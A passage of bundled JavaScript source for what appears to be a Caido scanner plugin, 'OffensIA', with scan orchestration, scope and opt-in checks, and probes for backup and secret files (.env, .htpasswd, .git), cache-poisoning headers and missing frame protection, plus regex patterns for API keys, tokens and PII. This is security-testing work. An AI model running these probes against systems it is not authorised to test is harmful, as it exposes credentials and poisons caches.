  if (typeof evidence !== "string" || evidence.trim().length < 15) throw new Error("Describe the manual verification evidence");
  const store = FindingsStore.get();
  const stored = store.get(id);
  if (!stored) throw new Error("Finding no longer exists in this project");
  if (stored.nativeFindingID !== void 0) return stored;
  const sdk = getSDK();
  const reqResp = await sdk.requests.get(stored.requestID);
  if (!reqResp || store.get(id) !== stored) throw new Error("Finding request is unavailable in this project");
  const candidate = { ...stored, severity, validationStatus: "confirmed", confirmationMethod: "manual" };
  await publishConfirmedFinding(sdk, candidate, reqResp.request, evidence.trim());
  if (store.get(id) !== stored) throw new Error("Project changed while confirming the finding");
  Object.assign(stored, candidate, { confirmationEvidence: evidence.trim(), confirmedAt: Date.now() });
  await Promise.all((stored.occurrences ?? [{ requestID: stored.historyRequestID }]).filter((item) => item.requestID != null).map((item) => markHistoryWithRetry(sdk, item.requestID, severity)));
  return stored;
}
async function apiStartActiveScan(_sdk, requestIDs, scanSelection) {
  const sdk = getSDK();
  const configStore = ConfigStore.get();
  const checksStore = ChecksStore.get();
  const scannerStore = ScannerStore.get();
  const findingsStore = FindingsStore.get();
  const userConfig = configStore.getUserConfig();
  if (!scanSelection || typeof scanSelection !== "object" || !Array.isArray(scanSelection.checkIDs)) {
    throw new Error("Explicit scan selection required");
  }
  const { checkIDs, crawl, directoryBruteforce, loginSqlProbes, spring4ShellWriteProbe = false, jsfRceProof = false } = scanSelection;
  if (![crawl, directoryBruteforce, loginSqlProbes].every((flag) => typeof flag === "boolean")) {
    throw new Error("Scan selection flags must be explicit booleans");
  }
  if (typeof spring4ShellWriteProbe !== "boolean") throw new Error("JSP write opt-in must be a boolean");
  if (typeof jsfRceProof !== "boolean") throw new Error("JSF RCE opt-in must be a boolean");
  if (!checkIDs.every((id) => typeof id === "string" && id.length > 0)) {
    throw new Error("Scan selection contains an invalid check ID");
  }
  const selectedIDs = new Set(checkIDs);
  if (selectedIDs.size !== checkIDs.length || selectedIDs.has("content-discovery")) {
    throw new Error("Duplicate check or discovery selected outside its explicit options");
  }
  if (crawl || directoryBruteforce) selectedIDs.add("content-discovery");
  if (selectedIDs.size === 0) throw new Error("Select at least one check or discovery action");
  if (loginSqlProbes && !selectedIDs.has("form-link-attack")) {
    throw new Error("Login SQL probes require the Form Link Attack check");
  }
  if (selectedIDs.has("spring4shell-jsp-proof") !== spring4ShellWriteProbe) {
    throw new Error("Spring4Shell JSP proof requires both its check and the per-scan JSP write opt-in");
  }
  if (selectedIDs.has("jsf-deser-rce-proof") !== jsfRceProof) throw new Error("JSF RCE proof requires both its check and the per-scan RCE opt-in");
  if (["jsf-deser-dns-proof", "jsf-deser-rce-proof", "log4shell"].some((id) => selectedIDs.has(id))) await jsfOobSettings(sdk);
  if (userConfig.scanMode === "passive") {
    throw new Error("Passive profile selected; active scan is disabled");
  }
  const availableActive = checksStore.select({ type: "active", overrides: userConfig.activeOverrides });
  const availablePassive = checksStore.select({ type: "passive", overrides: userConfig.passive.overrides });
  const availableIDs = new Set([...availableActive, ...availablePassive].map((check) => check.metadata.id));
  const unavailable = [...selectedIDs].filter((id) => !availableIDs.has(id));
  if (unavailable.length > 0) throw new Error(`Selected checks unavailable or disabled: ${unavailable.join(", ")}`);
  const activeChecks = availableActive.filter((check) => selectedIDs.has(check.metadata.id));
  const passiveChecks = availablePassive.filter((check) => selectedIDs.has(check.metadata.id));
  const allChecks = [...activeChecks, ...passiveChecks];
  if (requestIDs.length === 0) throw new Error("No requests selected for active scan");
  for (const id of requestIDs) {
    const entry = await sdk.requests.get(id);
    if (!entry || !sdk.requests.inScope(entry.request)) {
      throw new Error(`Active scan blocked: request ${id} is missing or outside Caido scope`);
    }
  }
  const budget = scanBudgetForProfile(userConfig.scanMode);
  const registry = createRegistry();
  for (const check of allChecks) {
    registry.register(check);
  }
  const config = {
    aggressivity: userConfig.scanMode === "light" ? ScanAggressivity.LOW : userConfig.scanMode === "medium" ? ScanAggressivity.MEDIUM : ScanAggressivity.HIGH,
    profile: userConfig.scanMode,
    scopeIDs: [],
    concurrentChecks: userConfig.defaults.concurrentChecks,
    maxRequests: budget.maxRequests,
    maxDiscoveredTargets: crawl ? budget.maxDiscoveredTargets : 0,
    selectedCheckIDs: [...selectedIDs],
    allowCrawling: crawl,
    allowDirectoryBruteforce: directoryBruteforce,
    allowLoginSqlProbes: loginSqlProbes,
    allowSpring4ShellWriteProbe: spring4ShellWriteProbe,
    allowJsfRceProof: jsfRceProof,
    concurrentRequests: userConfig.defaults.concurrentRequests,
    concurrentTargets: userConfig.defaults.concurrentTargets,
    requestsDelayMs: userConfig.defaults.requestsDelayMs,
    scanTimeout: 30 * 60,
    checkTimeout: 5 * 60,
    requestTimeout: userConfig.requestTimeout,
    severities: ["info", "low", "medium", "high", "critical"]
  };
  const runnable = registry.create(sdk, config);
  const sessionId = createPrefixedRandomId("ascan-");
  scannerStore.addSession({
    id: sessionId,
    status: "running",
    config,
    requestIDs,
    discoveredTargets: 0,
    findings: [],
    checksTotal: allChecks.length * requestIDs.length,
    checksCompleted: 0,
    progress: [],
    requestLogs: [],
    requestsTotal: 0,
    startedAt: Date.now()
  });
  scannerStore.addRunnable(sessionId, runnable);
  runnable.on("scan:request-log", (entry) => {
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    RequestLogStore.get().upsert(sessionId, entry);
    const index = session.requestLogs.findIndex((item) => item.id === entry.id);
    if (index >= 0) session.requestLogs[index] = entry;
    else {
      session.requestLogs.push(entry);
      session.requestsTotal += 1;
    }
  });
  runnable.on("scan:target-discovered", ({ checksTotal }) => {
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    session.discoveredTargets = (session.discoveredTargets ?? 0) + 1;
    session.checksTotal += checksTotal;
  });
  runnable.on("scan:check-started", ({ checkID, targetRequestID }) => {
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    session.progress.push({
      checkID,
      targetRequestID,
      status: "running",
      findings: 0,
      requestsSent: 0
    });
  });
  runnable.on("scan:check-progress", ({ checkID, targetRequestID, stepName, requestsSent }) => {
    const session = scannerStore.getSession(sessionId);
    const entry = session?.progress.find(
      (p) => p.checkID === checkID && p.targetRequestID === targetRequestID && p.status === "running"
    );
    if (entry) {
      entry.stepName = stepName;
      entry.requestsSent = requestsSent;
    }
  });
  runnable.on("scan:check-skipped", () => {
    const session = scannerStore.getSession(sessionId);
    if (session) session.checksCompleted += 1;
  });
  runnable.on("scan:check-finished", ({ checkID, targetRequestID }) => {
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    const entry = session.progress.find(
      (p) => p.checkID === checkID && p.targetRequestID === targetRequestID
    );
    if (entry) entry.status = "completed";
    session.checksCompleted += 1;
  });
  runnable.on("scan:check-failed", ({ checkID, targetRequestID, errorMessage }) => {
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    const entry = session.progress.find(
      (p) => p.checkID === checkID && p.targetRequestID === targetRequestID
    );
    if (entry) {
      entry.status = "failed";
      entry.errorMessage = errorMessage;
    } else session.progress.push({ checkID, targetRequestID, status: "failed", findings: 0, errorMessage });
    session.checksCompleted += 1;
  });
  runnable.on("scan:finding", async ({ finding, checkID, targetRequestID }) => {
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    session.findings.push(finding);
    const entry = session.progress.find(
      (p) => p.checkID === checkID && p.targetRequestID === targetRequestID
    );
    if (entry) entry.findings += 1;
    const reqResp = await sdk.requests.get(finding.correlation.requestID);
    if (!reqResp || scannerStore.getSession(sessionId) !== session) return;
    const stored = storedFindingFor(finding, {
      id: createPrefixedRandomId("find-"),
      checkID,
      sessionID: sessionId,
      requestID: finding.correlation.requestID,
      historyRequestID: targetRequestID,
      host: reqResp.request.getHost(),
      path: reqResp.request.getPath(),
      detectedAt: Date.now()
    });
    const isNew = findingsStore.add(stored);
    if (!isNew) return;
    if (stored.validationStatus === "confirmed") {
      void publishConfirmedFinding(sdk, stored, reqResp.request).catch((error) => {
        handleAutomaticPublicationError(sdk, stored, error);
      });
    }
  });
  void runnable.run(requestIDs).then((result) => {
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    if (session.status === "stopping") {
      session.status = "cancelled";
      session.finishedAt = Date.now();
      return;
    }
    switch (result.kind) {
      case "Finished":
        session.status = "completed";
        session.finishedAt = Date.now();
        break;
      case "Interrupted":
        session.status = result.reason === "RequestLimit" ? "completed" : "cancelled";
        session.interruptReason = result.reason;
        if (result.reason === "RequestLimit") session.error = "Limite de requests atingido";
        session.finishedAt = Date.now();
        break;
      case "Error":
        session.status = "failed";
        session.error = result.error;
        session.finishedAt = Date.now();
        sdk.console.error(`OffensIA scan ${sessionId} failed: ${result.error}`);
        break;
    }
  }).catch((error) => {
    const session = scannerStore.getSession(sessionId);
    if (!session) return;
    session.status = "failed";
    session.error = error instanceof Error ? error.message : String(error);
    session.finishedAt = Date.now();
    sdk.console.error(`OffensIA scan ${sessionId} failed: ${session.error}`);
  });
  return sessionId;
}
async function apiCancelScanSession(_sdk, id) {
  const store = ScannerStore.get();
  const session = store.getSession(id);
  if (!session || session.status !== "running" && session.status !== "paused") return;
  session.status = "stopping";
  const runnable = store.getRunnable(id);
  await runnable?.cancel("Cancelled");
}
function apiPauseScanSession(_sdk, id) {
  const store = ScannerStore.get();
  const session = store.getSession(id);
  if (!session || session.status !== "running") return;
  store.getRunnable(id)?.pause();
  session.status = "paused";
}
function apiResumeScanSession(_sdk, id) {
  const store = ScannerStore.get();
  const session = store.getSession(id);
  if (!session || session.status !== "paused") return;
  store.getRunnable(id)?.resume();
  session.status = "running";
}
async function apiDeleteScanSession(_sdk, id) {
  const store = ScannerStore.get();
  const session = store.getSession(id);
  if (!session) return;
  if (session.status === "running" || session.status === "paused" || session.status === "stopping") {
    await store.getRunnable(id)?.cancel("Cancelled");
  }
  store.deleteSession(id);
}

// packages/backend/src/utils/key.ts
var keyStrategy = () => {
  const parts = [];
  const add = (part) => {
    parts.push(part);
    return builder;
  };
  const builder = {
    withHost: () => add((ctx) => ctx.request.getHost().toLowerCase()),
    withPort: () => add((ctx) => String(ctx.request.getPort())),
    withPath: () => add((ctx) => ctx.request.getPath()),
    withBasePath: () => add((ctx) => ctx.request.getPath().split("/").slice(0, -1).join("/")),
    withMethod: () => add((ctx) => ctx.request.getMethod().toUpperCase()),
    withQuery: () => add((ctx) => ctx.request.getQuery()),
    withQueryKeys: () => add(
      (ctx) => Array.from(new URLSearchParams(ctx.request.getQuery()).keys()).sort().join(",")
    ),
    build: () => (ctx) => parts.map((fn) => fn(ctx)).join("::")
  };
  return builder;
};

// packages/backend/src/checks/tags.ts
var Tags = {
  ATTACK_SURFACE: "attack-surface",
  CLICKJACKING: "clickjacking",
  COMMAND_EXECUTION: "command-execution",
  COOKIES: "cookies",
  CORS: "cors",
  CRLF: "crlf",
  CRYPTOGRAPHY: "cryptography",
  CSP: "csp",
  CSRF: "csrf",
  CSS_INJECTION: "css-injection",
  DEBUG: "debug",
  DESERIALIZATION: "deserialization",
  ENFORCEMENT: "enforcement",
  ERROR_HANDLING: "error-handling",
  FILE_UPLOAD: "file-upload",
  FORM_ACTION: "form-action",
  FORM_HIJACKING: "form-hijacking",
  FRAME_ANCESTORS: "frame-ancestors",
  GRAPHQL: "graphql",
  HASH: "hash",
  HOST_HEADER: "host-header",
  HTTPONLY: "httponly",
  HTTP_SMUGGLING: "http-smuggling",
  IDOR: "idor",
  INFORMATION_DISCLOSURE: "information-disclosure",
  INFRASTRUCTURE: "infrastructure",
  INJECTION: "injection",
  INPUT_VALIDATION: "input-validation",
  JWT: "jwt",
  LDAP: "ldap",
  LOG4J: "log4j",
  MASS_ASSIGNMENT: "mass-assignment",
  NOSQL: "nosql",
  OPEN_REDIRECT: "open-redirect",
  PARAMETER_POLLUTION: "parameter-pollution",
  PASSWORD: "password",
  PROTOTYPE_POLLUTION: "prototype-pollution",
  RCE: "rce",
  REDIRECT: "redirect",
  REPORT_ONLY: "report-only",
  SCRIPT_SRC: "script-src",
  SECURE: "secure",
  SECURITY_HEADERS: "security-headers",
  SENSITIVE_DATA: "sensitive-data",
  SQLI: "sqli",
  SSRF: "ssrf",
  SSTI: "ssti",
  STYLE_SRC: "style-src",
  SUPPLY_CHAIN: "supply-chain",
  SYNTAX: "syntax",
  TEMPLATE: "template",
  TLS: "tls",
  UI_REDRESSING: "ui-redressing",
  VALIDATION: "validation",
  WEB_CACHE: "web-cache",
  XSS: "xss",
  XXE: "xxe",
  X_FRAME_OPTIONS: "x-frame-options",
  CLOUD: "cloud",
  JAVASCRIPT: "javascript",
  CICD: "cicd",
  SECRET: "secret",
  FRAMEWORK: "framework",
  API: "api",
  AUTH: "auth",
  EMAIL: "email",
  MIXED_CONTENT: "mixed-content",
  PII: "pii",
  RATE_LIMIT: "rate-limit",
  SESSION: "session",
  SSI: "ssi",
  XPATH: "xpath",
  ACCESS_CONTROL: "access-control",
  DIRECTORY_LISTING: "directory-listing",
  SUBDOMAIN_TAKEOVER: "subdomain-takeover"
};

// packages/backend/src/checks/backup-files/index.ts
function buildProbes(basePath) {
  const suffixes = [".bak", ".old", ".orig", ".save", ".swp", ".tmp", "~", ".copy"];
  const probes = [];
  for (const suffix of suffixes) {
    probes.push({
      path: basePath + suffix,
      severity: Severity.MEDIUM,
      description: `Backup file \`${basePath + suffix}\``
    });
  }
  const sensitiveFiles = [
    { path: "/.git/HEAD", severity: Severity.HIGH, description: "Exposed Git repository metadata" },
    { path: "/.svn/entries", severity: Severity.HIGH, description: "Exposed SVN repository metadata" },
    { path: "/.env", severity: Severity.HIGH, description: "Exposed environment configuration file" },
    { path: "/.env.local", severity: Severity.HIGH, description: "Exposed local environment file" },
    { path: "/.env.production", severity: Severity.HIGH, description: "Exposed production environment file" },
    { path: "/wp-config.php.bak", severity: Severity.HIGH, description: "WordPress config backup" },
    { path: "/config.php.bak", severity: Severity.HIGH, description: "PHP config backup" },
    { path: "/database.yml", severity: Severity.HIGH, description: "Exposed database configuration" },
    { path: "/config/database.yml", severity: Severity.HIGH, description: "Exposed Rails database configuration" },
    { path: "/.htpasswd", severity: Severity.HIGH, description: "Exposed HTTP authentication credentials" },
    { path: "/server-status", severity: Severity.MEDIUM, description: "Apache server-status page" },
    { path: "/server-info", severity: Severity.MEDIUM, description: "Apache server-info page" }
  ];
  probes.push(...sensitiveFiles);
  return probes;
}
var backup_files_default = defineCheck(({ step }) => {
  step("getBaseline", async (state, context) => {
    const basePath = context.target.request.getPath();
    const probes = buildProbes(basePath);
    const baselineSpec = context.target.request.toSpec();
    baselineSpec.setPath("/nonexistent_baseline_" + Math.random().toString(36).substring(2, 10));
    try {
      const { response } = await context.sdk.requests.send(baselineSpec);
      const baselineBodyLength = response?.getBody()?.toText()?.length ?? 0;
      const baselineStatus = response?.getCode() ?? 404;
      return continueWith({
        nextStep: "probeFiles",
        state: { probes, baselineBodyLength, baselineStatus }
      });
    } catch {
      return continueWith({
        nextStep: "probeFiles",
        state: { probes, baselineBodyLength: 0, baselineStatus: 404 }
      });
    }
  });
  step("probeFiles", async (state, context) => {
    if (state.probes.length === 0) {
      return done({ state });
    }
    const [current, ...remaining] = state.probes;
    if (current === void 0) {
      return done({ state });
    }
    try {
      const spec = context.target.request.toSpec();
      spec.setPath(current.path);
      const { request, response } = await context.sdk.requests.send(spec);
      if (response !== void 0) {
        const statusCode = response.getCode();
        const body = response.getBody()?.toText();
        if (statusCode === 200 && body !== void 0 && body.length > 0 && Math.abs(body.length - state.baselineBodyLength) > 50) {
          return done({
            findings: [
              {
                name: `Sensitive File Discovered: ${current.path}`,
                description: `${current.description} is accessible.

**Path:** \`${current.path}\`
**Response size:** ${body.length} bytes
**Baseline 404 size:** ${state.baselineBodyLength} bytes`,
                severity: current.severity,
                correlation: {
                  requestID: request.getId(),
                  locations: []
                }
              }
            ],
            state: { ...state, probes: remaining }
          });
        }
      }
    } catch {
    }
    return continueWith({
      nextStep: "probeFiles",
      state: { ...state, probes: remaining }
    });
  });
  return {
    metadata: {
      id: "backup-files",
      name: "Backup & Sensitive File Discovery",
      description: "Discovers backup files, version control metadata, and sensitive configuration files",
      type: "active",
      tags: [Tags.INFORMATION_DISCLOSURE, Tags.SENSITIVE_DATA],
      severities: [Severity.MEDIUM, Severity.HIGH],
      aggressivity: {
        minRequests: 2,
        maxRequests: 25
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withBasePath().build(),
    initState: () => ({
      probes: [],
      baselineBodyLength: 0,
      baselineStatus: 404
    })
  };
});

// packages/backend/src/checks/cache-poisoning/index.ts
var CACHE_POISON_TESTS = [
  {
    header: "X-Forwarded-Host",
    value: "evil-cache-test.example.com",
    description: "X-Forwarded-Host reflected in cached response"
  },
  {
    header: "X-Original-URL",
    value: "/evil-cache-test",
    description: "X-Original-URL reflected in cached response"
  },
  {
    header: "X-Rewrite-URL",
    value: "/evil-cache-test",
    description: "X-Rewrite-URL reflected in cached response"
  },
  {
    header: "X-Forwarded-Scheme",
    value: "nothttps",
    description: "X-Forwarded-Scheme reflected in cached response"
  }
];
var cache_poisoning_default = defineCheck(({ step }) => {
  step("testHeaders", async (state, context) => {
    if (state.currentTestIndex >= CACHE_POISON_TESTS.length) {
      return done({ state });
    }
    const test = CACHE_POISON_TESTS[state.currentTestIndex];
    if (test === void 0) {
      return done({ state });
    }
    const poisonSpec = context.target.request.toSpec();
    poisonSpec.setHeader(test.header, test.value);
    try {
      await context.sdk.requests.send(poisonSpec);
    } catch {
      return continueWith({
        nextStep: "testHeaders",
        state: { currentTestIndex: state.currentTestIndex + 1 }
      });
    }
    const verifySpec = context.target.request.toSpec();
    const { request: verifyReq, response: verifyResp } = await context.sdk.requests.send(verifySpec);
    if (verifyResp !== void 0) {
      const body = verifyResp.getBody()?.toText() ?? "";
      const headers = verifyResp.getHeaders();
      const allHeaderValues = Object.values(headers).flat().join(" ");
      const fullResponse = body + " " + allHeaderValues;
      if (fullResponse.includes(test.value)) {
        return done({
          findings: [
            {
              name: `Web Cache Poisoning via ${test.header}`,
              description: `The unkeyed header \`${test.header}\` is reflected in the cached response. A clean follow-up request (without the header) still returns the injected value \`${test.value}\`.

**Header injected:**
\`\`\`
${test.header}: ${test.value}
\`\`\`

**${test.description}**

This allows an attacker to poison the cache and serve malicious content to other users.`,
              severity: Severity.HIGH,
              correlation: {
                requestID: verifyReq.getId(),
                locations: []
              }
            }
          ],
          state
        });
      }
    }
    return continueWith({
      nextStep: "testHeaders",
      state: { currentTestIndex: state.currentTestIndex + 1 }
    });
  });
  return {
    metadata: {
      id: "cache-poisoning",
      name: "Web Cache Poisoning",
      description: "Detects web cache poisoning via unkeyed headers such as X-Forwarded-Host, X-Original-URL, X-Rewrite-URL, and X-Forwarded-Scheme",
      type: "active",
      tags: [Tags.WEB_CACHE],
      severities: [Severity.HIGH],
      aggressivity: {
        minRequests: 2,
        maxRequests: CACHE_POISON_TESTS.length * 2
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({
      currentTestIndex: 0
    })
  };
});

// packages/backend/src/checks/clickjacking-header/index.ts
var clickjacking_header_default = defineCheck(({ step }) => {
  step("checkFraming", (state, context) => {
    const { response, request } = context.target;
    if (response === void 0) {
      return done({ state });
    }
    const contentType = response.getHeader("content-type")?.[0]?.toLowerCase();
    if (contentType === void 0 || !contentType.includes("text/html") || response.getCode?.() >= 300 || /attachment/i.test(response.getHeader("content-disposition")?.[0] ?? "")) {
      return done({ state });
    }
    const xFrameOptions = response.getHeader("x-frame-options")?.[0];
    const csp = response.getHeader("content-security-policy")?.[0];
    const hasFrameAncestors = csp !== void 0 && csp.toLowerCase().includes("frame-ancestors");
    if (xFrameOptions === void 0 && !hasFrameAncestors) {
      return done({
        findings: [
          {
            name: "Clickjacking: Missing Frame Protection",
            description: "This HTML response includes neither X-Frame-Options nor an enforced CSP frame-ancestors directive. The route may be embeddable. A clickjacking vulnerability requires a browser reproduction of a sensitive user action; absent headers alone do not prove impact.\n\nRemediation: set X-Frame-Options or CSP frame-ancestors according to the intended framing policy.",
            severity: Severity.LOW,
            correlation: { requestID: request.getId(), locations: [] }
          }
        ],
        state
      });
    }
    return done({ state });
  });
  return {
    metadata: {
      id: "clickjacking-header",
      name: "Missing Clickjacking Protection",
      description: "Flags HTML routes without framing restrictions as clickjacking candidates; browser impact needs separate proof",
      type: "passive",
      tags: [Tags.CLICKJACKING, Tags.X_FRAME_OPTIONS],
      severities: [Severity.LOW],
      aggressivity: {
        minRequests: 0,
        maxRequests: 0
      }
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({}),
    when: (target) => target.response !== void 0
  };
});

// packages/backend/src/checks/sensitive-discoverer/index.ts
function entropy(value) {
  const counts = /* @__PURE__ */ new Map();
  for (const char of value) counts.set(char, (counts.get(char) ?? 0) + 1);
  let result = 0;
  for (const count of counts.values()) {
    const probability = count / value.length;
    result -= probability * Math.log2(probability);
  }
  return result;
}
function plausibleGenericSecret(match) {
  const value = /[:=]\s*['"]?([A-Za-z0-9_\-!@#$%+/=]{12,})/.exec(match)?.[1];
  if (!value || /example|sample|placeholder|dummy|changeme|your[_-]?key|^x+$|^0+$/i.test(value)) return false;
  return entropy(value) >= 3.5;
}
function validIPv4(match) {
  return match.split(".").every((part) => Number(part) <= 255);
}
function validIBAN(match) {
  const compact = match.replace(/\s/g, "").toUpperCase();
  if (!/^[A-Z]{2}\d{2}[A-Z0-9]{11,30}$/.test(compact)) return false;
  const rearranged = compact.slice(4) + compact.slice(0, 4);
  let remainder = 0;
  for (const char of rearranged) {
    const digits = /[A-Z]/.test(char) ? String(char.charCodeAt(0) - 55) : char;
    for (const digit of digits) remainder = (remainder * 10 + Number(digit)) % 97;
  }
  return remainder === 1;
}
function luhn(num) {
  const digits = num.replace(/\D/g, "");
  if (digits.length < 13 || digits.length > 19) return false;
  let sum = 0;
  let alt = false;
  for (let i = digits.length - 1; i >= 0; i--) {
    let d = parseInt(digits[i], 10);
    if (alt) {
      d *= 2;
      if (d > 9) d -= 9;
    }
    sum += d;
    alt = !alt;
  }
  return sum % 10 === 0;
}
function validCPF(raw) {
  const c = raw.replace(/\D/g, "");
  if (c.length !== 11 || /^(\d)\1{10}$/.test(c)) return false;
  const calc = (len) => {
    let s = 0;
    for (let i = 0; i < len; i++) s += parseInt(c[i], 10) * (len + 1 - i);
    const r = s * 10 % 11;
    return r === 10 ? 0 : r;
  };
  return calc(9) === parseInt(c[9], 10) && calc(10) === parseInt(c[10], 10);
}
function validCNPJ(raw) {
  const c = raw.replace(/\D/g, "");
  if (c.length !== 14 || /^(\d)\1{13}$/.test(c)) return false;
  const calc = (len) => {
    const w = len === 12 ? [5, 4, 3, 2, 9, 8, 7, 6, 5, 4, 3, 2] : [6, 5, 4, 3, 2, 9, 8, 7, 6, 5, 4, 3, 2];
    let s = 0;
    for (let i = 0; i < len; i++) s += parseInt(c[i], 10) * w[i];
    const r = s % 11;
    return r < 2 ? 0 : 11 - r;
  };
  return calc(12) === parseInt(c[12], 10) && calc(13) === parseInt(c[13], 10);
}
var RULES = [
  // ---- Secrets / keys / tokens
  { id: "aws-access-key", name: "AWS Access Key ID", re: /\b(?:AKIA|ASIA)[0-9A-Z]{16}\b/, severity: Severity.LOW, validate: (match) => !/EXAMPLE$/i.test(match), keywords: ["AKIA", "ASIA"] },
  { id: "aws-secret", name: "AWS Secret Access Key", re: /aws_secret_access_key\s*[=:]\s*['"]?[A-Za-z0-9/+]{40}/i, severity: Severity.HIGH },
  { id: "google-api-key", name: "Google API Key", re: /AIza[0-9A-Za-z_\-]{35}/, severity: Severity.HIGH },
  { id: "gcp-sa", name: "GCP Service Account JSON", re: /"type"\s*:\s*"service_account"/, severity: Severity.HIGH },
  { id: "github-token", name: "GitHub Token", re: /gh[pousr]_[0-9A-Za-z]{36,}/, severity: Severity.HIGH },
  { id: "github-fine-grained", name: "GitHub fine-grained token", re: /github_pat_[0-9A-Za-z_]{40,}/, severity: Severity.HIGH, keywords: ["github_pat_"] },
  { id: "gitlab-pat", name: "GitLab PAT", re: /glpat-[0-9A-Za-z_\-]{20}/, severity: Severity.HIGH },
  { id: "slack-token", name: "Slack Token", re: /xox[baprs]-[0-9A-Za-z\-]{10,}/, severity: Severity.HIGH },
  { id: "slack-webhook", name: "Slack webhook", re: /https:\/\/hooks\.slack\.com\/services\/[A-Za-z0-9/_-]{20,}/, severity: Severity.HIGH, keywords: ["hooks.slack.com/services/"] },
  { id: "discord-webhook", name: "Discord webhook", re: /https:\/\/(?:discord(?:app)?\.com)\/api\/webhooks\/\d{17,20}\/[A-Za-z0-9_-]{40,}/, severity: Severity.HIGH, keywords: ["/api/webhooks/"] },
  { id: "pypi-token", name: "PyPI API token", re: /pypi-[A-Za-z0-9_-]{32,128}/, severity: Severity.HIGH, keywords: ["pypi-"] },
  { id: "stripe-key", name: "Stripe Live Key", re: /(?:sk|rk)_live_[0-9A-Za-z]{24,}/, severity: Severity.CRITICAL },
  { id: "twilio-sid", name: "Twilio Account SID", re: /AC[0-9a-fA-F]{32}/, severity: Severity.MEDIUM },
  { id: "sendgrid", name: "SendGrid Key", re: /SG\.[0-9A-Za-z_\-]{22}\.[0-9A-Za-z_\-]{43}/, severity: Severity.HIGH },
  { id: "private-key", name: "Private Key block", re: /-----BEGIN (?:RSA |EC |DSA |OPENSSH |PGP )?PRIVATE KEY-----[\s\S]{32,4096}?-----END (?:RSA |EC |DSA |OPENSSH |PGP )?PRIVATE KEY-----/, severity: Severity.HIGH, keywords: ["-----BEGIN"] },
  { id: "jwt", name: "JSON Web Token", re: /eyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+/, severity: Severity.LOW },
  { id: "basic-auth-url", name: "Credentials in URL", re: /https?:\/\/[^/\s:@]+:[^/\s:@]+@/, severity: Severity.HIGH },
  { id: "generic-secret", name: "Generic secret assignment", re: /(?:api[_-]?key|secret|passwd|password|token|access[_-]?token|client[_-]?secret)['"]?\s*[:=]\s*['"]?[0-9A-Za-z_\-!@#$%+/=]{12,}/i, severity: Severity.MEDIUM, validate: plausibleGenericSecret, keywords: ["key", "secret", "passwd", "password", "token"] },
  { id: "database-url", name: "Database URL with credentials", re: /(?:postgres(?:ql)?|mysql|mariadb|mongodb(?:\+srv)?|redis|amqp):\/\/[^\s:@/]{1,100}:[^\s@/]{4,150}@[^\s/"'<>]{3,180}(?:\/[^\s"'<>]{0,120})?/i, severity: Severity.HIGH, keywords: ["://"] },
  { id: "cloudflare-token", name: "Cloudflare API token assignment", re: /cloudflare[_ -]?(?:api[_ -]?)?(?:token|key)['"]?\s*[:=]\s*['"]?[A-Za-z0-9_-]{40}/i, severity: Severity.HIGH, keywords: ["cloudflare"] },
  { id: "bearer-token", name: "Hardcoded bearer token", re: /\bBearer\s+[A-Za-z0-9._~+/-]{24,}={0,2}\b/i, severity: Severity.MEDIUM, validate: (match) => entropy(match.replace(/^Bearer\s+/i, "")) >= 3.5, keywords: ["bearer "] },
  { id: "azure-storage-key", name: "Azure Storage connection string", re: /DefaultEndpointsProtocol=https?;AccountName=[A-Za-z0-9]{3,24};AccountKey=[A-Za-z0-9+/]{60,}={0,2}/i, severity: Severity.HIGH, keywords: ["AccountKey="] },
  { id: "openai-key", name: "OpenAI API key candidate", re: /\bsk-(?:proj-|svcacct-)[A-Za-z0-9_-]{40,}/, severity: Severity.HIGH, keywords: ["sk-"] },
  { id: "anthropic-key", name: "Anthropic API key candidate", re: /\bsk-ant-(?:api03|admin01)-[A-Za-z0-9_-]{40,}/, severity: Severity.HIGH, keywords: ["sk-ant-"] },
  { id: "firebase", name: "Firebase URL", re: /[a-z0-9.-]+\.firebaseio\.com/, severity: Severity.LOW },
  // ---- SQL errors / banners (information disclosure)
  { id: "sql-error", name: "SQL error message", re: /(SQL syntax.*MySQL|valid MySQL result|PostgreSQL.*ERROR|ORA-\d{5}|Unclosed quotation mark|SQLite\/JDBC|SQLSTATE\[)/i, severity: Severity.MEDIUM },
  { id: "stack-trace", name: "Stack trace / exception", re: /(Traceback \(most recent call last\)|at java\.[\w.]+\(|System\.\w+Exception|Fatal error:.*on line \d+|\.rb:\d+:in)/, severity: Severity.MEDIUM },
  { id: "server-banner", name: "Software version banner", re: /(Apache\/\d+\.\d+\.\d+|nginx\/\d+\.\d+|PHP\/\d+\.\d+\.\d+|OpenSSL\/\d+\.\d+|Microsoft-IIS\/\d+\.\d+)/, severity: Severity.INFO },
  { id: "internal-ip", name: "Internal IP address", re: /\b(?:10\.\d{1,3}\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3}|172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3})\b/, severity: Severity.LOW, validate: validIPv4 },
  { id: "public-ip", name: "Public IPv4 address reference", re: /\b(?:\d{1,3}\.){3}\d{1,3}\b/, severity: Severity.INFO, validate: (match) => validIPv4(match) && !/^(?:10\.|127\.|192\.168\.|169\.254\.|172\.(?:1[6-9]|2\d|3[01])\.)/.test(match) },
  // ---- Contextual references and PII candidates. A match is not proof of exposure.
  { id: "rg", name: "Brazilian RG candidate", re: /\b(?:RG|registro\s+geral)\s*(?:n[ºo.]?\s*)?[:#-]?\s*\d{1,2}\.?\d{3}\.?\d{3}-?[0-9Xx]\b/i, severity: Severity.INFO, keywords: ["RG", "registro geral"] },
  { id: "passport", name: "Passport number candidate", re: /\b(?:passport|passaporte|passport[_ ]?number)\s*[:#-]?\s*[A-Z0-9]{6,9}\b/i, severity: Severity.INFO, keywords: ["passport", "passaporte"] },
